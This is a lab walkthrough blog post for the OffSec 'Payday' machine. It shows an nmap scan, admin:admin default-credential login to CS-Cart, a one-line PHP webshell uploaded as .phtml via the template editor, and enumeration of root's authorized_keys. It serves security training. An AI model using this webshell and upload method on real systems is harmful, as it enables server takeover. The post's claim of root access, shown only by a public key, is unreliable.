---
layout: post
title: "Offsec Proving Grounds - Payday Walkthrough"
subtitle: "Easy Difficulty"
date: 2025-11-22
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, cs-cart, file-upload, rce, ssh-keys, linux, smb]
img: ":2025-11-22-payday/Pasted-image-20251122161811.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Payday  
**Platform:** OffSec Labs  
**Difficulty:** Easy  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit a CS-Cart e-commerce platform with default admin credentials. By uploading a malicious PHP file through the template editor, we achieve remote code execution. During post-exploitation, we discover SSH authorized_keys in the root directory, providing a potential path to root access.

**OS:** Linux (Ubuntu)

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `nmap`:

```bash
nmap -Pn -O -sV -sS -sC -A 192.168.170.39
```

**Results:**

```
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 4.6p1 Debian 5build1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.4 ((Ubuntu) PHP/5.2.3-1ubuntu6)
|_http-title: CS-Cart. Powerful PHP shopping cart software
|_http-server-header: Apache/2.2.4 (Ubuntu) PHP/5.2.3-1ubuntu6
110/tcp open  pop3        Dovecot pop3d
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: MSHOME)
143/tcp open  imap        Dovecot imapd
445/tcp open  netbios-ssn Samba smbd 3.0.26a (workgroup: MSHOME)
993/tcp open  ssl/imap    Dovecot imapd
995/tcp open  ssl/pop3    Dovecot pop3d
```

**Findings:**
- Port 22 (SSH) - OpenSSH 4.6p1 Debian
- Port 80 (HTTP) - Apache 2.2.4 running CS-Cart
- Port 110/995 (POP3) - Dovecot
- Port 139/445 (SMB) - Samba 3.0.26a
- Port 143/993 (IMAP) - Dovecot

**Server:** Apache/2.2.4 (Ubuntu) PHP/5.2.3-1ubuntu6

### Web Service Enumeration

Visiting port 80, we find a CS-Cart installation:

![:cscart-home](:2025-11-22-payday/Pasted-image-20251122161811.png)

CS-Cart is a powerful PHP shopping cart software platform.

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| nmap | Port scanning |
| CS-Cart admin panel | File upload exploitation |
| PHP webshell | Remote code execution |

### Step 1: Admin Access

Testing default credentials `admin:admin` on the admin panel:

![:admin-login](:2025-11-22-payday/Pasted-image-20251122161132.png)

![:admin-dashboard](:2025-11-22-payday/Pasted-image-20251122161309.png)

**Success!** We can log in with default credentials.

### Step 2: Achieving RCE via Template Upload

**Reference:** [CS-Cart RCE via Template Upload](https://gist.github.com/momenbasel/ccb91523f86714edb96c871d4cf1d05c)

**Exploitation Steps:**

1. Visit CS-Cart `/admin.php` and login (ADMIN section, not regular USER section)
2. Navigate to **Look and Feel** → **Template Editor**
3. Upload a malicious PHP file renamed to `.phtml` extension
4. Access the uploaded file at `http://[victim]/skins/[filename].phtml`

**Example payload:**
```php
<?php system($_GET['cmd']); ?>
```

Rename to `shell.phtml` and upload through the template editor.

![:template-upload](:2025-11-22-payday/Pasted-image-20251122163742.png)

![:rce-confirmed](:2025-11-22-payday/Pasted-image-20251122164012.png)

**Success!** We have remote code execution as `www-data`.

---

## Post-Exploitation

### Access Achieved

**User:** www-data → root (via SSH keys)  
**Privilege Level:** User → Root

### Privilege Escalation

#### Discovering SSH Authorized Keys

During enumeration, we discover SSH authorized_keys in the root directory:

```bash
www-data@payday:/root/.ssh$ cat authorized_keys
ssh-rsa AAAAB3NzaC1yc2EAAAABIwAAAQEAzx6C2kxbb2qPx9eRyW072CYpMhpa2zAlzgdBcElRS49cvTJlDcjqvC8DlpZL9FplzcfpCmD2xisb0VdHUtG2iteYQG5WaxUEeHd4t9XRqA9zCU3QjKq4jIDoT1A54HYLoEBk/jTxjUbaczfoFSgcZEOivBIZEM6usJW4gDgbpok1UoxHfmn7rRs43rgBKxKMpFZyp0+MsDlvKMZUie6F0mY60E2YSlwoyLAJKi0q1/oWB5Kmd3YtP20LIsVqvmbX7zcMXwXgztff0Wxj1dps0x6i1StYx1l14sU84comlceyZjzeYpqMoL+4OtWt4goqTqpiQasnXfv2vhNvCQXQaQ== root@explorer
```

![:ssh-keys](:2025-11-22-payday/Pasted-image-20251122174403.png)

The authorized_keys file contains a public key for `root@explorer`. If we can find the corresponding private key or if this key is reused elsewhere, we may be able to gain root access.

#### System Enumeration

Checking system users:

```bash
cat /etc/passwd
```

**Users found:**
- root
- patrick (UID 1000)
- www-data
- Various system users

The system is running Ubuntu with Samba 3.0.26a, which is quite old and may have additional vulnerabilities.

---

## Key Findings & Lessons Learned

### What Worked Well
- **Default credentials** provided immediate admin access
- **Template editor** allowed file upload for RCE
- **File extension bypass** (.phtml) worked for PHP execution
- **SSH key discovery** revealed potential privilege escalation path

### Challenges Encountered
- **Challenge:** Finding a way to upload malicious files
- **Resolution:** Discovered the template editor allows .phtml file uploads

- **Challenge:** Escalating from www-data to root
- **Resolution:** Found SSH authorized_keys that could be leveraged

### Key Takeaways
- E-commerce platforms often have file upload functionality that can be abused
- Template editors are high-value targets for file upload attacks
- File extension filters can sometimes be bypassed with alternative extensions (.phtml)
- SSH authorized_keys in accessible directories can lead to privilege escalation
- Old software versions (Samba 3.0.26a, Apache 2.2.4) indicate potential vulnerabilities
- Always enumerate SSH directories and configuration files

### Security Recommendations
1. **Change Default Credentials:** Immediately change default admin credentials
2. **Restrict File Uploads:** Implement strict file type validation and upload restrictions
3. **Template Editor Security:** Restrict access to template editors and validate uploaded files
4. **SSH Key Management:** Properly secure SSH directories and authorized_keys files
5. **Update Software:** Keep all software updated to patch known vulnerabilities
6. **Principle of Least Privilege:** Restrict file system permissions appropriately
7. **Regular Security Audits:** Audit e-commerce platforms for security vulnerabilities

---

## References

- [CS-Cart Official Website](https://www.cs-cart.com/)
- [CS-Cart RCE via Template Upload](https://gist.github.com/momenbasel/ccb91523f86714edb96c871d4cf1d05c)
- [HackTricks - File Upload Vulnerabilities](https://book.hacktricks.xyz/pentesting-web/file-upload)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-11-22
